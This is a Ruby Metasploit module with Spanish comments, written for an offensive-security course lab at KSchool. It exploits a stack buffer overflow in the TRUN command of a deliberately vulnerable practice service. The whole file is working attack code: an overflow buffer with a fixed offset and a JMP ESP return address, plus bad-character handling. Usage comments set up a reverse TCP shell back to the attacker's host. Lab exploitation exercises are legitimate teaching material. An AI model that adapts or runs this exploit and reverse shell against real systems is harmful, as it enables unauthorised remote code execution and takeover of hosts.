##
# Modulo de Metasploit para el laboratorio DKS (Seguridad Ofensiva - KSchool).
#
# Automatiza el exploit "a mano" del stack buffer overflow de vulnserver-dks
# (comando TRUN). Mismo offset, misma direccion JMP ESP y misma estructura de
# payload que el exploit manual en Python; aqui Metasploit genera la shellcode,
# evita los badchars y gestiona la sesion.
#
# Instalacion:
#   mkdir -p ~/.msf4/modules/exploits/linux/dks
#   cp vulnserver_dks_trun.rb ~/.msf4/modules/exploits/linux/dks/
#
# Uso:
#   msfconsole -q
#   use exploit/linux/dks/vulnserver_dks_trun
#   set RHOSTS <ip_del_contenedor_vulnerable>
#   set PAYLOAD linux/x86/shell_reverse_tcp
#   set LHOST <ip_del_atacante>
#   set LPORT 4444
#   check        # comprobacion ligera del servicio
#   exploit
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'vulnserver-dks TRUN Command Stack Buffer Overflow',
        'Description' => %q{
          Stack buffer overflow en el comando TRUN del servicio de practicas
          vulnserver-dks. El servicio copia (strcpy) los datos del comando en un
          buffer de pila de 500 bytes sin comprobar el tamano. El binario se
          compila sin stack canary, con pila ejecutable (NX off) y sin PIE, por
          lo que se reutiliza un gadget "JMP ESP" interno de direccion fija.
          Solo para uso en el laboratorio aislado de la asignatura.
        },
        'Author' => [ 'Manuel S. Lemos <DKS / KSchool>' ],
        'License' => MSF_LICENSE,
        'References' => [ [ 'URL', 'https://localhost/lab-dks' ] ],
        'Platform' => 'linux',
        'Arch' => ARCH_X86,
        'Privileged' => false,
        'Payload' => {
          'Space' => 2000,
          # 0x00 corta strcpy; 0x0a/0x0d los recorta el protocolo de texto.
          'BadChars' => "\x00\x0a\x0d",
          'DisableNops' => true
        },
        'Targets' => [
          [
            'vulnserver-dks Linux x86 (sin ASLR / sin NX / sin canary)',
            {
              'Offset' => 512,          # bytes hasta sobrescribir EIP
              'Ret' => 0x08049450,      # direccion del gadget JMP ESP (FF E4)
              'Nops' => 16              # colchon de NOPs antes de la shellcode
            }
          ]
        ],
        'DefaultTarget' => 0,
        'DisclosureDate' => '2026-01-01'
      )
    )

    register_options([ Opt::RPORT(9999) ])
  end

  # Comprobacion ligera: el servicio responde su banner de bienvenida.
  def check
    connect
    banner = sock.get_once(-1, 3)
    disconnect
    if banner && banner.include?('vulnserver-dks')
      Exploit::CheckCode::Appears
    else
      Exploit::CheckCode::Safe
    end
  rescue ::Rex::ConnectionError
    Exploit::CheckCode::Unknown
  end

  def exploit
    connect

    banner = sock.get_once(-1, 3)
    print_status("Banner recibido: #{banner.to_s.strip}") if banner

    buf  = rand_text_alpha(target['Offset'])      # relleno (sin badchars)
    buf << [ target.ret ].pack('V')               # EIP -> JMP ESP (little-endian)
    buf << make_nops(target['Nops'])              # colchon de NOPs
    buf << payload.encoded                         # shellcode generada por MSF

    print_status("Offset=#{target['Offset']}  Ret=0x#{target.ret.to_s(16)}  Payload=#{payload.encoded.length} bytes")
    print_status("Enviando comando TRUN (#{buf.length} bytes de datos)...")

    sock.put("TRUN " + buf + "\r\n")

    handler        # gestiona la sesion (p. ej. shell inverso)
    disconnect
  end
end
